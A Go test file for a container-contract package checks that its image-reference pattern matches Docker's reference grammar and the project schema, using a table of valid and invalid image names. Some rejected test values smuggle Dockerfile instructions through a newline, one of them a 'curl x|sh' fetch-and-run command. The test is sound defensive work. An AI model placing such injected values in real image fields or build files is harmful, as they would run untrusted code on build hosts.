package contract

import (
	"fmt"
	"strings"
	"testing"

	"github.com/distribution/reference"
)

// TestImageRefPattern keeps imageRefPattern in step with Docker's reference
// grammar (distribution/reference) and with every image pattern in
// schemas/contract.schema.json (#165).
func TestImageRefPattern(t *testing.T) {
	want := "^" + reference.NameRegexp.String() + "(?::" + reference.TagRegexp.String() + ")?(?:@sha256:[0-9a-f]{64})?$"
	if imageRefPattern != want {
		t.Errorf("imageRefPattern drifted from distribution/reference:\n got %s\nwant %s", imageRefPattern, want)
	}

	// Every "image" property in the schema uses the same pattern.
	n := 0
	var walk func(node any, loc string)
	walk = func(node any, loc string) {
		switch v := node.(type) {
		case map[string]any:
			if props, ok := v["properties"].(map[string]any); ok {
				if img, ok := props["image"].(map[string]any); ok {
					if p, ok := img["pattern"]; ok {
						n++
						if p != imageRefPattern {
							t.Errorf("%s/properties/image: pattern %q, want imageRefPattern", loc, p)
						}
					}
				}
			}
			for k, c := range v {
				walk(c, loc+"/"+k)
			}
		case []any:
			for i, c := range v {
				walk(c, fmt.Sprintf("%s/%d", loc, i))
			}
		}
	}
	walk(loadSchema(t), "#")
	if n != 4 {
		t.Errorf("found %d image patterns in the schema, want 4 (base, sidecar, state, state sidecar override)", n)
	}

	digest := "@sha256:" + strings.Repeat("0", 64)
	for _, tc := range []struct {
		ref string
		ok  bool
	}{
		{"nginx", true},
		{"nginx:1.27", true},
		{"nginx:1.27" + digest, true},
		{"nginx" + digest, true},
		{"docker.io/library/nginx:1.27-alpine", true},
		{"ghcr.io/owner/repo/sub:v1.0.0_rc1", true},
		{"localhost:5000/a/b:t", true},
		{"[::1]:5000/a:t", true},
		{"Registry.Example.com/a:t", true},
		{"", false},
		{"Nginx:1.27", false},
		{"nginx:1.27\nRUN id", false},
		{"nginx:1.27 AS x", false},
		{" nginx", false},
		{"nginx:\t1", false},
		{"nginx:" + strings.Repeat("a", 129), false},
		{"nginx:-x", false},
		{"nginx@sha256:abc", false},
		{"nginx@sha512:" + strings.Repeat("0", 128), false},
		{"evil/img:latest\nRUN curl x|sh\n#" + digest, false},
	} {
		got := CheckImageRef(tc.ref) == nil
		if got != tc.ok {
			t.Errorf("CheckImageRef(%q) ok=%v, want %v", tc.ref, got, tc.ok)
		}
		// Docker's parser agrees (apart from the sha256-only digest rule).
		if tc.ok {
			if _, err := reference.ParseNormalizedNamed(tc.ref); err != nil {
				t.Errorf("%q: CheckImageRef accepts it, reference.ParseNormalizedNamed: %v", tc.ref, err)
			}
		} else if !strings.Contains(tc.ref, "@sha") {
			if _, err := reference.ParseNormalizedNamed(tc.ref); err == nil {
				t.Errorf("%q: CheckImageRef rejects it, reference.ParseNormalizedNamed accepts it", tc.ref)
			}
		}
	}
}
